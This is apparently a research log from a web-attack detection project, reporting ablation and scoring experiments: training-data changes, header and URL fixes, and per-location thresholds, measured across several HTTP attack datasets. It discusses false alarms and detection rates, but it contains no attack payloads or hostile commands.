| Swap + sqrt + alpha 1e-6 together | **+2.94 (+2.01 to +4.42) 5/5** | +0.72 (+0.46 to +1.42) 5/5 | **+13.77 (+12.56 to +15.05) 5/5** | **+8.47 (+4.79 to +12.16) 5/5** | **+7.80 (+4.97 to +10.42) 5/5** | **+4.41 (+2.50 to +6.33) 5/5** | +2.88 (+1.52 to +4.95) 5/5 |
| Distinct threshold (v2: request) | +0.02 (−0.18 to +0.40) 1/5 | +0.17 (−0.31 to +1.25) 1/5 | −0.03 (−1.64 to +2.05) 3/5 | −1.37 (−6.52 to +1.43) 4/5 | −0.24 (−1.62 to +1.01) 4/5 | −0.19 (−0.95 to +0.69) 4/5 | −0.19 (−0.68 to +0.11) 3/5 |
| v3 seed spread | 0.90 | 1.10 | 2.60 | 7.30 | 3.10 | 3.28 | 3.72 |

### AUC (option C)

| v3 change | Validation | ModSec-WP | ECML | SR-BH X-WAD | ATRDF | CSIC |
|---|---|---|---|---|---|---|
| URL values (training) | −0.0000 (−0.0003 to +0.0003) 2/5 | +0.0021 (−0.0054 to +0.0083) 3/5 | −0.0020 (−0.0093 to +0.0034) 3/5 | −0.0109 (−0.0205 to +0.0047) 4/5 | +0.0095 (−0.0518 to +0.1030) 3/5 | −0.0018 (−0.0210 to +0.0153) 2/5 |
| Swap values (training) | +0.0001 (−0.0004 to +0.0004) 3/5 | −0.0017 (−0.0037 to +0.0028) 4/5 | −0.0024 (−0.0092 to +0.0028) 3/5 | −0.0059 (−0.0165 to −0.0008) 5/5 | +0.0107 (−0.0315 to +0.1130) 2/5 | −0.0041 (−0.0134 to +0.0066) 3/5 |
| Type cap 25% | +0.0001 (−0.0001 to +0.0002) 3/5 | −0.0013 (−0.0036 to +0.0008) 4/5 | −0.0019 (−0.0029 to −0.0008) 5/5 | −0.0077 (−0.0121 to −0.0032) 5/5 | −0.0014 (−0.0257 to +0.0225) 3/5 | −0.0026 (−0.0050 to −0.0003) 5/5 |
| Decoding-pass feature | +0.0000 (+0.0000 to +0.0001) 2/5 | −0.0003 (−0.0020 to +0.0007) 2/5 | −0.0009 (−0.0026 to +0.0027) 4/5 | −0.0020 (−0.0049 to +0.0014) 4/5 | −0.0031 (−0.0247 to +0.0084) 3/5 | +0.0012 (−0.0019 to +0.0030) 4/5 |
| Length feature | +0.0001 (+0.0001 to +0.0001) 5/5 | −0.0006 (−0.0028 to +0.0016) 3/5 | +0.0010 (+0.0000 to +0.0021) 4/5 | −0.0004 (−0.0012 to +0.0009) 3/5 | +0.0061 (−0.0026 to +0.0192) 4/5 | −0.0004 (−0.0011 to +0.0004) 4/5 |
| base64 (training rows and scoring) | +0.0001 (−0.0001 to +0.0003) 4/5 | −0.0006 (−0.0072 to +0.0078) 3/5 | −0.0017 (−0.0041 to +0.0004) 4/5 | **−0.0136 (−0.0224 to −0.0086) 5/5** | +0.0360 (+0.0082 to +0.0947) 5/5 | +0.0001 (−0.0050 to +0.0065) 3/5 |
| Normal weight sqrt (v2: log) | +0.0002 (+0.0001 to +0.0002) 5/5 | +0.0005 (−0.0014 to +0.0019) 3/5 | +0.0020 (+0.0002 to +0.0037) 5/5 | −0.0017 (−0.0081 to +0.0011) 2/5 | +0.0317 (+0.0114 to +0.0754) 5/5 | +0.0014 (+0.0009 to +0.0023) 5/5 |
| alpha 1e-6 (v2: 2e-6) | +0.0005 (+0.0004 to +0.0006) 5/5 | −0.0009 (−0.0026 to +0.0006) 3/5 | −0.0036 (−0.0045 to −0.0029) 5/5 | −0.0038 (−0.0064 to −0.0022) 5/5 | −0.0020 (−0.0211 to +0.0070) 2/5 | +0.0020 (−0.0009 to +0.0040) 4/5 |
| Swap + sqrt + alpha 1e-6 together | **+0.0136 (+0.0098 to +0.0189) 5/5** | −0.0039 (−0.0071 to −0.0013) 5/5 | **+0.0126 (+0.0072 to +0.0249) 5/5** | **+0.2074 (+0.1894 to +0.2164) 5/5** | **+0.1326 (+0.1052 to +0.1972) 5/5** | +0.0078 (+0.0014 to +0.0174) 5/5 |
| v3 seed spread | 0.0008 | 0.0060 | 0.0048 | 0.0124 | 0.0919 | 0.0201 |

"Det." is detection and "FA" is false alarms, in points. The last two rows of the first two
tables: the "Distinct threshold" row needs no run (see above). Its path-rule cell is empty,
because the script compares only the model there.

### Other clear effects of single changes

The tables show only some sets. These are all other clear effects of the single runs:

- **URL values:** fewer option B false alarms on ModSec-WP (−1.49 points, −4.23 to −0.01,
  5/5) and on ATRDF (−0.44, −2.04 to +0.15, 4/5).
- **Type cap:** fewer false alarms on ATRDF (C −0.20, −0.88 to 0.00, 4/5; B −0.41, −1.19 to
  0.00, 4/5). The v3 ATRDF false alarms are already almost 0.
- **base64:** a lower AUC on SR-BH X-WAD (C −0.0136, −0.0224 to −0.0086, 5/5; B −0.0135).
- **alpha 1e-6:** a lower ECML AUC with option B (−0.0045, −0.0061 to −0.0034, 5/5), and more
  option B detection on the ModSecurity logs (+9.17, +4.36 to +14.14, 5/5).
- **Distinct threshold:** fewer option C false alarms on the injected test (−0.13, 4/5),
  ModSec-WP (−0.80, 4/5) and SR-BH X-WAD (−0.79, 4/5).

### Options B and C, and the path rule (from `seeds-v3`)

- **Option C minus option B:** more ECML detection (+2.96, +1.87 to +3.42, 5/5) and a higher
  ECML AUC (+0.0236, +0.0227 to +0.0247, 5/5), and fewer false alarms on the injected test (−0.12, 5/5). All three are
  clear. On validation, option C finds 0.19 points less and gives 0.19 points fewer false
  alarms (5/5 each, not measurable).
- **Model OR path rule minus the model alone (option C):** ModSecurity logs +64.93 (+60.44 to
  +73.91) and CSIC +4.95, both clear. On ECML the rule adds +2.30 points of false alarms (2.22 to
  2.37 on every seed). The rule has no seed, so this cost is almost fixed, but it is smaller than
  the ECML spread, so our rule calls it "not measurable". On validation the rule adds +0.02
  detection and no false alarms.

### The combined run (swap + sqrt + alpha 1e-6 off together)

The single runs pointed at swap values, the sqrt weight and alpha 1e-6 for the ECML false alarms,
but each single effect was small. So one more run turned off all three together. The result is
much larger than the sum of the three single effects:

| | v2 | v3 | v3 without the three |
|---|---|---|---|
| Validation, option C (detection / false alarms) | 96.48 / 0.32 | 98.37 / 0.76 | 91.20 / 0.02 |
| Validation, option B | 98.19 / 0.45 | 98.56 / 0.95 | 95.62 / 0.23 |
| ModSec-WP detection, B / C | 81.02 / 78.69 | 92.08 / 91.58 | 78.31 / 75.48 |
| ECML false alarms, B / C | 7.78 / 3.99 | 11.58 / 11.11 | 3.11 / 1.38 |
| SR-BH X-WAD detection, C | 38.48 | 72.09 | 19.45 |
| Distinct threshold on validation, B | 2.43–2.95 | 0.77–2.25 | 2.56–3.08 |
| Distinct threshold on validation, C | 3.67–4.05 | 1.32–2.40 | 3.50–4.20 |

v2 uses its own method (request) for the results and the distinct method for the thresholds
in the last two rows. The values are means over the 5 seeds; the thresholds are the lowest and
highest seed.

- **The three changes stand in for each other.** Without all three, the distinct threshold goes
  back to the v2 level, and option C again misses many attacks, as in v2. In each single run,
  the threshold stays low (option C: 1.37–2.81 without swap values, 1.46–2.60 with the log
  weight, 1.43–2.23 with alpha 2e-6). So any one of the three is enough, and a single run shows
  only a small effect.
- **Validation shows the effect.** Together the three changes give clearly more validation
  detection (C +7.17, B +2.94) and a higher validation AUC (C +0.0136). So the change is in the
  ranking, not only in the threshold. Validation false alarms rise too (C +0.74, B +0.72, 5/5),
  but by our rule this is not measurable.

### ECML false alarms with option B (7.8% → 11.6%)

- Paired by seed, v3 minus v2 is +3.81 points (−0.36 to +7.41, 4/5). The v3 seeds alone go from
  7.98% to 15.28%, a spread of 7.30 points. So with 5 seeds, our rule cannot show a single effect
  of 1–2 points on this set.
- **No single change is a clear cause.** The single effects do not add up: the 8 single runs
  give −2.20 points together.
- **Swap values, the sqrt weight and alpha 1e-6 together cause the rise.** Together they add
  +8.47 points (+4.79 to +12.16, 5/5, clear), more than v3 minus v2. They do this mainly through
  the lower threshold.
- Of the three, **alpha 1e-6** has the most stable single effect: +1.55 (+0.40 to +2.80) with
  option B and +2.84 (+1.17 to +4.35) with option C, all 5 seeds. It also lowers the ECML AUC
  with option B (−0.0045, clear), and v3 minus v2 is −0.0049. Swap values (+0.73, 4/5) and the
  sqrt weight (+0.49, 4/5) push in the same direction.
- Inside v3, the threshold of each seed explains most of the spread. With option B, the seed
  with the lowest threshold (0.77) has the most ECML false alarms (15.28%), and the seed with the
  highest threshold (2.25) has the fewest (7.98%).
- **The false alarms are the price of the detection.** Without the three changes, ECML detection
  also falls, by 7.80 points (B) and 15.95 points (C), both clear, and so does validation
  detection.

### ModSec-WP detection with option B (81.0% → 92.1%)

- Paired by seed, v3 minus v2 is +11.06 points (+9.62 to +12.72, 5/5).
- **Swap values are the clear single cause:** +3.60 (−1.02 to +7.62, 4/5) with option B, and
  +7.34 (+3.69 to +8.82, 5/5) with option C.
- With option C, the **type cap** (+4.18, 5/5) and **alpha 1e-6** (+3.13, 5/5) are clear too.
  With option B they are not measurable (+1.83 with 3/5; +1.40 with 5/5, below the spread).
- Swap values, the sqrt weight and alpha 1e-6 together add +13.77 (B) and +16.10 (C), both clear.
  So these three explain the whole rise.
- These changes also make ModSec-WP stable. With all v3 changes, option C goes from 90.26% to
  92.73%. Without swap values it goes from 81.71% to 89.04%, without the type cap from 81.25% to
  91.73%, and without alpha 1e-6 from 82.55% to 91.21%.

### Verdict per change

"Validation" means that validation shows the effect. "Test only" means that only test sets show
it; such an effect cannot choose a setting.

| v3 change | Verdict | Where | Evidence |
|---|---|---|---|
| URL values | Helped a little | Fewer option B false alarms on ModSec-WP (−1.49) and ATRDF (−0.44). No measurable effect on detection or on validation | Test only |
| Swap values | Helped | ModSec-WP detection (C +7.34, B +3.60). Alone, no measurable effect on validation | Test only (alone); validation (with the sqrt weight and alpha 1e-6) |
| Type cap 25% | Helped | ModSec-WP detection (C +4.18), fewer ATRDF false alarms. On validation, all 5 seeds find slightly less (−0.26), below the spread | Test only |
| Decoding-pass feature | No measurable effect | Nowhere | – |
| Length feature | No measurable effect | Nowhere | – |
| base64 | Hurt a little | Lower SR-BH X-WAD AUC (−0.0136). No measurable effect on detection or false alarms | Test only |
| Normal weight sqrt | No measurable effect alone | Helped together with swap values and alpha 1e-6 | Validation (together) |
| alpha 1e-6 | Helped and hurt | Helped: ModSec-WP (C +3.13), ModSecurity logs (B +9.17). Hurt: ECML AUC (B −0.0045); all 5 seeds also give more ECML false alarms, below the spread | Test only (alone); validation (together) |
| Swap + sqrt + alpha 1e-6 | Helped, with a cost | Validation detection (C +7.17, B +2.94) and AUC (C +0.0136); detection on every test set. Cost: ECML false alarms (B +8.47, C +9.73), SR-BH X-WAD false alarms (C +3.84), injected-test false alarms (C +0.19, B +0.27) | Validation |
| Distinct threshold | Helped | Fewer option C false alarms on the injected test, ModSec-WP and SR-BH X-WAD. No measurable effect on validation | Test only |
| Option C (against B) | Helped | ECML detection (+2.96) and AUC, fewer injected-test false alarms | Test only |
| Path rule | Helped, with a cost | ModSecurity logs (+64.93), CSIC (+4.95). Cost: +2.30 ECML false alarms on every seed | Test only |

### v4 base (recommendation, not trained)

**The v3 preset as it is:** option C, the distinct threshold and the path rule, with all eight
v3 training and feature changes.

- No change hurts validation measurably. Validation clearly supports swap values, the sqrt
  weight and alpha 1e-6 together.
- These three also cause the higher ECML false alarms. But any one of them is enough on
  validation, and validation cannot choose which one to drop. Only test sets show a difference
  (alpha 1e-6 lowers the ECML AUC, but it helps ModSec-WP), and the test sets must not choose.
  If a later step must lower the ECML false alarms with a setting, alpha 2e-6 is the first
  candidate to test.
- The planned fixes (normal header values such as `Cookie2: $Version`, `http://` URLs) are the
  way to lower the ECML and SR-BH false alarms. Undoing the three changes would remove the
  detection too.
- The decoding-pass and length features had no measurable effect. The plan already removes the
  decoding-pass feature as a fix; step A shows that this costs nothing measurable. That fix is
  not part of the base.
- Keep base64: its only clear effect is a small AUC loss on SR-BH X-WAD (test only), and the
  planned deserialization fix needs the decoded text.

**For the test method:** one change at a time can hide changes that stand in for each other.
Here, any one of three changes kept the threshold low. So a later step should also test such
groups together.

### Problems during the ablations

- After a restart of WSL, `systemd-run --user --scope -p MemoryMax=...` put the run into
  `app.slice`, and there the memory controller was off. So the limit did nothing, and the first
  two runs (URL values, swap values) have no memory peak. The fix: `--slice=lorica.slice`. A
  test (600 MB under a 300 MB limit) must stop with "Killed". The [README](../README.md) now
  has this command and the test.
- The first chain of runs was stopped after the swap run, and a new chain with the fix ran the
  rest. The swap run had finished normally.

## Step B1: `http://` URLs and standard header values

Step B1 of the [improvement plan](improvement-plan.md), 5 December 2026. Two fixes for false
alarms add new normal (label 0) training rows. Nothing else changes: the v3 preset, the same 5
seeds (2026–2030) and the same validation and test requests. The numbers come from
`data/processed/model/b1-*/manifest.json` and `data/processed/model/b1-vs-v3/manifest.json`
(`scripts/compare_ablations.py --runs`).

### The new training rows

`training-set-v3-b1` is `training-set-v3` plus two new origins:

| Origin | Rows | What | Location |
|---|---|---|---|
| `url-http` | 50,000 | `http://` forms of the 52,252 distinct URLs of the training sites (the URLs of origin `url-value`). Each variant: `www.` removed or added with probability 1/2 (added only to a domain without a subdomain; 28% of the rows have `www.`); the path kept, removed, or taken from another training URL; about half get a query of a training URL; 21% are percent-encoded as a whole, as URL values in query and cookie fields often are. 8,094 variants were already training fields and were not added | query 49%, body-form 26%, cookie 25% (the table of `url-value`) |
| `header-std` | 49,962 | Values of standard request headers, made by `scripts/header_values.py` from the grammar and the examples of RFC 9110 (Accept and Accept-* with q-values, If-Match with ETags, If-Range, Range, HTTP-dates in the three formats, Via, Max-Forwards, From, Upgrade, Expect, Content-Type), RFC 9111 (Cache-Control, Pragma), RFC 7234 (Warning), RFC 7617, 6750 and 7616 (Basic, Bearer and Digest Authorization), X-Forwarded-For, and RFC 2965 (`Cookie2: $Version="1"`). Host names and addresses are the reserved example domains and documentation addresses. The module reads no file. Copies: how many times the generator made the value (`$Version="1"`: 427). 38 values were already training fields and were not added | header |

The new rows have their own random generator. They are put in at random places after the order
of all other rows is final. So:

- With `--exclude-origin url-http header-std`, the training rows are exactly the rows of
  `training-set-v3`, in the same order. The check: all 1,626,630 rows are equal, row by row, and
  the validation and test files have the same content hash. Seed 2026 trained this way has
  exactly the coefficients and thresholds of `baseline-v3` and of seed 2026 of `seeds-v3`, and
  the same validation and injected-test results. `tests/test_step_b1.py` builds a small set two
  times and checks the same.
- So each run below differs from `seeds-v3` only by its new rows, and the effects are paired by
  seed.

| Run | Training rows | New rows | Time | Memory peak |
|---|---|---|---|---|
| `b1-http-urls` | 1,673,660 | `url-http` | 750 s | 5.66 GB, swap 0.002 GB |
| `b1-header-values` | 1,673,622 | `header-std` | 747 s | 5.73 GB, swap 0.07 GB |
| `b1-both` | 1,723,622 | both | 749 s | 5.76 GB, swap 0.06 GB |

The training set build had a peak of 7.0 GB (with the file cache, no swap). The cache took
160 s and 3.90 GB of disk. We deleted it after the runs.

### Results: the mean of the 5 seeds

| Set | Option | v3 (`seeds-v3`) | `http://` URLs | Header values | Both |
|---|---|---|---|---|---|
| Validation | C | 98.37 / 0.76 | 98.44 / 0.94 | 98.40 / 1.47 | 98.44 / 1.22 |
| Validation | B | 98.56 / 0.95 | 98.73 / 2.05 | 98.71 / 2.08 | 98.64 / 1.63 |
| Injected test | C | 98.77 / 0.24 | 98.82 / 0.21 | 98.84 / 0.34 | 98.85 / 0.30 |
| ModSec-WP | C | 91.58 / 0.34 | 91.66 / 0.25 | 91.96 / 0.34 | 91.91 / 0.97 |
| ECML | C | 92.43 / 11.11 | 92.34 / 11.63 | 92.52 / 10.09 | 92.23 / 10.86 |
| ECML | B | 89.47 / 11.58 | 89.71 / 13.28 | 89.44 / 10.60 | 88.68 / 9.51 |
| SR-BH X-WAD | C | 72.09 / 3.90 | 39.27 / 0.28 | 67.26 / 3.16 | 42.29 / 0.31 |
| SR-BH X-WAD, detection at 1% false alarms on the set | C | 24.46 | 46.06 | 38.87 | 47.22 |
| ATRDF | C | 35.27 / 0.00 | 35.33 / 0.01 | 35.50 / 0.06 | 35.79 / 0.04 |
| CSIC | C | 18.68 / 0.02 | 19.25 / 0.02 | 18.85 / 0.02 | 18.36 / 0.02 |
| ModSecurity logs | C | 25.85 | 23.90 | 25.43 | 24.93 |

Each cell is detection / false alarms in %. "Detection at 1% false alarms on the set" puts the
threshold on the test set itself, so it only shows how well the model ranks the requests.

### Effects (fix minus v3), option C

The effect is the fix run minus `seeds-v3`, for each seed, in points: mean (lowest to highest)
and the number of seeds with the sign of the mean. A positive detection effect: the fix finds
more attacks. A negative false-alarm effect: the fix gives fewer false alarms. **Bold** means
clear, with the same rule as for the ablations.

| Fix | Validation det. | Validation FA | ModSec-WP det. | ECML FA | SR-BH X-WAD det. | SR-BH X-WAD FA | SR-BH X-WAD det. at 1% FA | ATRDF det. | ModSecurity logs det. |
|---|---|---|---|---|---|---|---|---|---|
| `http://` URLs | +0.07 (−0.32 to +0.32) 3/5 | +0.18 (−0.36 to +0.97) 2/5 | +0.08 (−0.28 to +1.06) 2/5 | +0.53 (−3.68 to +5.58) 3/5 | **−32.82 (−38.77 to −29.67) 5/5** | **−3.62 (−3.88 to −3.41) 5/5** | **+21.59 (+14.87 to +27.29) 5/5** | +0.07 (−2.99 to +3.54) 3/5 | −1.95 (−14.70 to +10.43) 3/5 |
| Header values | +0.03 (−0.73 to +0.97) 3/5 | +0.71 (+0.25 to +1.35) 5/5 | +0.38 (−1.18 to +2.19) 3/5 | −1.02 (−3.54 to +2.08) 3/5 | −4.83 (−28.46 to +3.87) 3/5 | −0.74 (−3.55 to +0.05) 3/5 | **+14.41 (+6.20 to +25.15) 5/5** | +0.23 (−2.05 to +3.35) 2/5 | −0.41 (−5.92 to +8.20) 2/5 |
| Both | +0.08 (−0.30 to +0.40) 3/5 | +0.47 (−1.20 to +1.92) 3/5 | +0.33 (−2.12 to +1.79) 4/5 | −0.25 (−7.79 to +4.74) 1/5 | **−29.80 (−32.78 to −26.48) 5/5** | **−3.59 (−3.75 to −3.49) 5/5** | **+22.76 (+19.27 to +25.43) 5/5** | +0.53 (−1.00 to +2.99) 4/5 | −0.91 (−13.75 to +10.15) 2/5 |
| v3 seed spread | 0.85 | 1.16 | 2.47 | 5.04 | 2.81 | 0.21 | 12.02 | 3.44 | 14.00 |

Option B, the effects that differ from option C:

| Fix | Validation FA | ECML FA | SR-BH X-WAD det. | SR-BH X-WAD FA |
|---|---|---|---|---|
| `http://` URLs | **+1.11 (+0.58 to +1.64) 5/5** | +1.69 (−5.57 to +5.56) 4/5 | **−30.55 (−37.13 to −25.79) 5/5** | **−3.21 (−4.88 to −0.44) 5/5** |
| Header values | **+1.13 (+0.49 to +1.57) 5/5** | −0.98 (−4.52 to +2.84) 4/5 | −4.25 (−26.43 to +4.51) 2/5 | −0.99 (−3.79 to +0.07) 2/5 |
| Both | +0.69 (−1.14 to +1.84) 4/5 | −2.08 (−9.80 to +3.08) 4/5 | **−29.07 (−31.36 to −27.23) 5/5** | **−3.67 (−4.20 to −3.25) 5/5** |
| v3 seed spread | 1.10 | 7.30 | 3.28 | 1.24 |

AUC, option C:

| Fix | Validation | ModSec-WP | ECML | SR-BH X-WAD | ATRDF | CSIC |
|---|---|---|---|---|---|---|
| `http://` URLs | −0.0001 (−0.0002 to +0.0001) 3/5 | **+0.0099 (+0.0039 to +0.0155) 5/5** | −0.0015 (−0.0046 to +0.0036) 4/5 | +0.0023 (−0.0150 to +0.0131) 3/5 | +0.0192 (−0.0542 to +0.0475) 4/5 | −0.0012 (−0.0140 to +0.0072) 2/5 |
| Header values | −0.0002 (−0.0009 to +0.0005) 3/5 | +0.0043 (+0.0001 to +0.0081) 5/5 | **+0.0070 (−0.0011 to +0.0105) 4/5** | **+0.0228 (+0.0054 to +0.0366) 5/5** | +0.0324 (−0.0534 to +0.0882) 3/5 | +0.0057 (−0.0111 to +0.0188) 4/5 |
| Both | −0.0002 (−0.0007 to +0.0002) 3/5 | **+0.0118 (+0.0081 to +0.0150) 5/5** | +0.0014 (−0.0059 to +0.0073) 3/5 | **−0.0453 (−0.0763 to +0.0126) 4/5** | −0.0125 (−0.1025 to +0.0498) 3/5 | −0.0026 (−0.0236 to +0.0092) 3/5 |
| v3 seed spread | 0.0008 | 0.0060 | 0.0048 | 0.0124 | 0.0919 | 0.0201 |

### What B1 shows

We looked at the test-set errors for this analysis (the scores of single values and the top
fields of the false alarms and the detected attacks). Nothing in the new rows comes from a test
set, and no choice used a test set.

1. **The `http://` fix removes the SR-BH cookie false alarms completely.** The cookie
   `comment_author_url_<hash>=http://www.example.com` scored 3.0–5.0 in v3, above the threshold
   of all 5 seeds. With the fix it scores −0.3 to 1.6 (`http://` URLs) or −3.0 to −0.4 (both),
   below the threshold of all 5 seeds. In v3 it was the top field of 14,771–15,015 of the
   15,361–16,207 SR-BH false alarms of each seed; with the fix, of none. SR-BH X-WAD false alarms fall from
   3.90% to 0.28–0.31%, and the SR-BH "original" false alarms from 19.0% to 6.1–6.6%.
2. **About half of the v3 SR-BH detection came from this normal cookie.** Many SR-BH attack
   requests carry the same WordPress cookie. In v3 seed 2026, the cookie was the top field of
   195,600 of the 373,896 detected attack requests: the model marked these requests because of
   the cookie, not because of the payload. With the fix, the model finds an SR-BH attack only
   through its payload, and option C detection falls from 72.1% to 39.3–42.3%. Per attack type
   (option C, v3 → both): CRLF 82.2% → 10.6%, SQL injection 88.0% → 57.6%, X-WAD 66.9% →
   26.5%, cmdi 91.1% → 83.0%, path traversal 93.8% → 93.3%. So the v3 number was too high, and
   the B1 number is the real detection of the payloads. At the same 1% false-alarm rate on the
   set, the fix finds about twice as many attacks (24.5% → 47.2%, clear). The SR-BH AUC falls
   with both fixes (−0.045, 4/5), because the cookie was more frequent in attack requests than
   in normal ones.
3. **The header fix removes the `Cookie2` false alarms, but the ECML rate stays.** In v3,
   `Cookie2: $Version="2"` was the top field of about 1,000 ECML false alarms (2.8% of the
   normal requests) in 3 of 5 seeds. With header values, in none of the 5 seeds; with both
   fixes, in 2 of 5. The training rows have the RFC 2965 value `$Version="1"`, not `"2"`. The
   ECML false-alarm rate does not fall measurably (−1.02, 3/5), because the per-seed threshold
   moves and other ECML values take the place: random synthetic values with quotes and
   brackets, in cookies, in the query and in `Pragma` (`l='iind'`). These are not standard
   header values, so normal header data cannot fix them (finding 9 of v2). The ECML AUC rises
   a little (+0.0070, clear).
4. **Validation does not change measurably, except option B false alarms.** Validation
   detection and AUC: no measurable effect. Option B false alarms rise by 1.1 points with each
   fix alone (clear), and by 0.69 with both (not measurable). The cause is mainly one value: a
   consent cookie (a TCF string of 151 of the 15,000 normal validation requests) is above the
   threshold in more seeds. With the distinct threshold, each value counts once, so one frequent
   value can move the request rate by about 1 point. A threshold for each location (step B2)
   may change this.
5. **Other sets: no measurable change.** ModSec-WP, ATRDF, CSIC and the ModSecurity logs stay
   inside the seed spread. The ModSec-WP AUC rises a little (+0.0118 with both, clear).

### B1 verdict

| Fix | Verdict | Evidence |
|---|---|---|
| `http://` URLs | Helped: removes a whole class of false alarms (SR-BH cookie URL) and shows the real SR-BH detection; ranking at 1% false alarms nearly doubles. Cost: none on validation detection; option B validation false alarms +1.1 (one consent cookie) | Test only (SR-BH); validation: no measurable loss |
| Header values | Helped a little: no more `Cookie2: $Version` false alarms; higher ECML and SR-BH AUC. The ECML rate does not fall measurably | Test only |
| Both | As `http://` URLs, plus most of the header effect | Test only; validation: no measurable change |

Recommendation (the decision is open): take both fixes into the v4 base. They add only normal
data from the training sites and from the HTTP standards, validation shows no measurable loss,
and they remove known false-alarm causes. From now on, compare SR-BH detection only with runs
that have the `http://` fix: the v3 SR-BH detection (72%) counted requests that the model found
through a normal cookie.

## Steps B2 and B3: a threshold for each location, long values in parts

Steps B2 and B3 of the [improvement plan](improvement-plan.md), 5 December 2026. Both change
only the scoring: no new training set and no training. `scripts/scoring_runs.py` scores the 5
seed models of `b1-both` (v3 with the two B1 fixes, the base of these steps) again, and for B2
also the 5 models of `seeds-v3`. The numbers come from
`data/processed/model/b2-location-thresholds{,-v3}/`, `b3-long-parts-{window,split}/` and the
comparisons `b2-b3-vs-b1/`, `b2-b3-vs-b1-request/` and `b2-vs-v3/` (each a `manifest.json`).
Commands: [scoring runs](model-plan.md#scoring-runs-steps-b2-and-b3).

The check: the script also scores in the way of `seed_runs.py`. All 1,264 compared numbers
(thresholds and results of both threshold methods, all sets and seeds) are equal to the
manifests of `b1-both` and of `seeds-v3`.

### What the two steps do

- **B2, a threshold for each location.** The budget of the one threshold is shared among the
  locations. With the one threshold (method distinct), 16–35 of the 76,217 distinct normal
  validation values (option C) are above the threshold, depending on the seed. B2 allows the
  same number, but each location gets the same share of its own distinct values above its
  threshold: 0.025–0.050% of them. A location with fewer than 2,000 distinct normal values
  (body-raw, referer-host, -path and -query) takes the threshold of all values together. A
  request is an alarm when one of its fields is above the threshold of its location. With the
  method "request", all location thresholds move by the same amount, so that 1% of the normal
  validation requests are above.
- **B3, long values in parts.** A value of more than 100 characters is also scored in parts,
  and the field gets the highest score of the value and its parts. Two methods
  (`scripts/value_parts.py`): **window**, windows of 100 characters with half overlap; and
  **split**, parts cut at `&`, `;`, `,` and white space, joined again up to 100 characters,
  with each `${...}` expression as a part alone. At most 64 parts for each value. The
  thresholds are set again with the parts.

### Results: the mean of the 5 seeds

Threshold method distinct (the v3 method). Each cell is detection / false alarms in %:

| Set | Option | `b1-both` | B2 | B3 window | B3 split |
|---|---|---|---|---|---|
| Validation | C | 98.44 / 1.22 | 98.62 / 1.91 | 97.25 / 0.37 | 97.52 / 0.39 |
| Validation | B | 98.64 / 1.63 | 98.83 / 2.08 | 97.35 / 0.43 | 97.62 / 0.41 |
| Injected test | C | 98.85 / 0.30 | 99.01 / 0.49 | 97.69 / 0.21 | 97.89 / 0.29 |
| ModSec-WP | C | 91.91 / 0.97 | 93.39 / 3.40 | 82.67 / 0.19 | 83.95 / 0.19 |
| ECML | C | 92.23 / 10.86 | 97.46 / 73.71 | 86.70 / 4.76 | 87.78 / 5.16 |
| ECML | B | 88.68 / 9.51 | 96.58 / 80.36 | 83.22 / 4.13 | 84.36 / 4.45 |
| SR-BH X-WAD | C | 42.29 / 0.31 | 46.42 / 8.63 | 38.43 / 0.17 | 40.09 / 0.21 |
| ATRDF | C | 35.79 / 0.04 | 37.53 / 0.47 | 33.55 / 0.07 | 33.68 / 0.07 |
| ATRDF log4shell (detection) | C | 0.7 | 6.0 | 0.3 | 0.6 |
| CSIC | C | 18.36 / 0.02 | 83.22 / 80.00 | 16.13 / 0.00 | 16.25 / 0.00 |
| ModSecurity logs (detection) | C | 24.93 | 32.80 | 11.07 | 12.01 |

How well each variant ranks the requests (option C): AUC, and the detection at 1% false alarms
with the threshold on the test set itself:

| Set | `b1-both` | B2 | B3 window | B3 split |
|---|---|---|---|---|
| Validation AUC | 0.9984 | 0.9977 | 0.9982 | 0.9983 |
| ModSec-WP AUC / det. at 1% | 0.9895 / 92.63 | 0.9784 / 80.40 | 0.9897 / 92.98 | 0.9899 / 93.02 |
| ECML AUC / det. at 1% | 0.9617 / 68.94 | 0.9301 / 64.01 | 0.9630 / 69.55 | 0.9632 / 70.23 |
| SR-BH X-WAD AUC / det. at 1% | 0.8541 / 47.22 | 0.8138 / 34.82 | 0.8191 / 48.34 | 0.8266 / 48.66 |
| ATRDF AUC / det. at 1% | 0.7855 / 38.61 | 0.7371 / 38.50 | 0.7890 / 38.15 | 0.7981 / 38.55 |
| CSIC AUC | 0.6091 | 0.5847 | 0.6091 | 0.6091 |

With the method request (1% of the normal validation requests), option C:

| Set | `b1-both` | B2 | B3 window | B3 split |
|---|---|---|---|---|
| Validation | 98.37 / 0.50 | 98.11 / 0.41 | 98.43 / 0.81 | 98.44 / 0.75 |
| ModSec-WP | 91.72 / 0.92 | 90.43 / 3.26 | 90.78 / 0.97 | 90.23 / 0.98 |
| ECML | 91.42 / 10.52 | 93.84 / 45.04 | 91.18 / 9.70 | 91.37 / 9.87 |
| SR-BH X-WAD | 41.47 / 0.42 | 41.99 / 4.99 | 43.97 / 0.42 | 44.70 / 0.46 |
| ATRDF | 34.93 / 0.03 | 35.17 / 0.01 | 34.96 / 0.13 | 35.25 / 0.23 |
| CSIC | 18.45 / 0.01 | 32.62 / 20.00 | 18.33 / 0.01 | 18.33 / 0.01 |

### Effects (variant minus `b1-both`), option C, method distinct

Paired by seed, in points: mean (lowest to highest) and the number of seeds with the sign of the
mean. **Bold** means clear: at least 4 of 5 seeds agree in sign and the mean is larger than the
seed spread of `b1-both` (last row).

| Variant | Validation det. | Validation FA | ModSec-WP det. | ECML FA | SR-BH X-WAD FA | SR-BH X-WAD det. at 1% FA | ATRDF log4shell det. | CSIC FA | ModSecurity logs det. |
|---|---|---|---|---|---|---|---|---|---|
| B2 | +0.18 (−0.04 to +0.64) 3/5 | +0.68 (+0.04 to +1.25) 5/5 | +1.48 (−0.37 to +3.81) 4/5 | **+62.85 (+34.87 to +84.01) 5/5** | **+8.32 (+4.50 to +13.12) 5/5** | **−12.40 (−18.34 to −6.95) 5/5** | **+5.32 (+2.90 to +6.94) 5/5** | **+79.98 (−0.02 to +100.00) 4/5** | +7.87 (+0.12 to +14.93) 5/5 |
| B3 window | **−1.19 (−1.80 to −0.95) 5/5** | −0.85 (−1.63 to −0.03) 5/5 | **−9.24 (−12.20 to −2.75) 5/5** | −6.10 (−7.93 to −3.58) 5/5 | **−0.14 (−0.18 to −0.09) 5/5** | +1.12 (−0.06 to +2.81) 4/5 | −0.32 (−0.68 to +0.00) 4/5 | −0.02 (−0.03 to +0.00) 4/5 | −13.87 (−26.15 to −8.17) 5/5 |
